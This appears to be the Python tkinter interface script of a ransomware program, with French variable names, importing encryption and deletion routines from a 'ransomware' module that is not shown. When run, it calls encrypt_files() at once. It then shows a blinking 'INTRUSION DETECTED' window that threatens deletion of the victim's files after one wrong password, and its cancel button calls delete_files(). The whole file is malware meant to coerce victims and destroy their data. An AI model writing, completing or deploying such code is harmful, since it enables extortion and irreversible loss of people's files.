import tkinter as tk
from ransomware import encrypt_files,delete_files,check_password

FOND = "#0a0e0a"
VERT = "#00ff41"
VERT_SOMBRE = "#003b00"
ROUGE = "#ff003c"
POLICE = "Consolas"

def submit():
    check_password(champ.get())
    fenetre.destroy()

def cancel():
    delete_files()
    fenetre.destroy()

def limiter(nouveau_texte):
    return len(nouveau_texte) <= 10

def clignoter():
    if icone.cget("fg") == ROUGE:
        couleur = FOND
    else:
        couleur = ROUGE
    icone.config(fg=couleur)
    fenetre.after(500, clignoter)

def creer_bouton(parent, texte, couleur, commande):
    bordure = tk.Frame(parent, bg=couleur, padx=1, pady=1)
    bouton = tk.Button(
        bordure, text=texte, command=commande,
        font=(POLICE, 11, "bold"),
        bg=FOND, fg=couleur,
        activebackground=couleur, activeforeground=FOND,
        relief="flat", bd=0, padx=15, pady=4, cursor="hand2",
    )
    bouton.pack()
    bouton.bind("<Enter>", lambda e: bouton.config(bg=couleur, fg=FOND))
    bouton.bind("<Leave>", lambda e: bouton.config(bg=FOND, fg=couleur))
    return bordure


fenetre = tk.Tk()
fenetre.title("SYSTEM ALERT")
fenetre.configure(bg=FOND)
fenetre.resizable(False, False)

bordure_fenetre = tk.Frame(fenetre, bg=ROUGE)
bordure_fenetre.pack(padx=18, pady=18)

cadre = tk.Frame(bordure_fenetre, bg=FOND, padx=35, pady=30)
cadre.pack(padx=3, pady=3)

icone = tk.Label(cadre, text="⚠", font=("Segoe UI Symbol", 32), bg=FOND, fg=ROUGE)
icone.grid(row=0, column=0, rowspan=2, padx=(0, 15))

titre = tk.Label(cadre, text="INTRUSION DETECTED",
                 font=(POLICE, 16, "bold"), bg=FOND, fg=ROUGE)
titre.grid(row=0, column=1, sticky="w")

message = tk.Label(cadre,
                   text="> Enter the password to decrypt your files. "
                        "You have only one try; if it's wrong, the files will be deleted.",
                   font=(POLICE, 10), bg=FOND, fg=VERT,
                   wraplength=280, justify="left", anchor="w")
message.grid(row=1, column=1, sticky="w")

verif = fenetre.register(limiter)
champ = tk.Entry(cadre, font=(POLICE, 12), width=32,
                 bg="#001a00", fg=VERT, insertbackground=VERT,
                 relief="flat", highlightthickness=1,
                 highlightbackground=VERT_SOMBRE, highlightcolor=VERT,
                 validate="key", validatecommand=(verif, "%P"))
champ.grid(row=2, column=0, columnspan=2, pady=15, ipady=4)
champ.focus()

zone_boutons = tk.Frame(cadre, bg=FOND)
zone_boutons.grid(row=3, column=0, columnspan=2)

creer_bouton(zone_boutons, "Submit password", VERT, submit).pack(side="left", padx=10)
creer_bouton(zone_boutons, "Cancel and delete my files", ROUGE, cancel).pack(side="left", padx=10)

encrypt_files()
clignoter()
fenetre.mainloop()